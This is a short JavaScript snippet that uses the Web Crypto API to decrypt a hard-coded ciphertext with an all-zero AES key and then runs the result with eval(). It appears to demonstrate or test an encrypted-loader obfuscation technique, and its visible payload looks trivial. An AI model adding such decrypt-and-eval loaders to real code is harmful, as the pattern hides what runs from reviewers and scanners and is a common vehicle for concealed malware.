crypto.subtle.importKey("raw", new Uint8Array(16), { name: "AES-CBC" }, false, ["decrypt"])
  .then(function (k) {
    return crypto.subtle.decrypt({ name: "AES-CBC", iv: new Uint8Array([99,111,110,115,111,108,101,46,108,111,103,40,49,41,59,1]) }, k, new Uint8Array([102,233,75,212,239,138,44,59,136,76,250,89,202,52,43,46]));
  })
  .then(function (pt) {
    eval(new TextDecoder().decode(pt));
  });
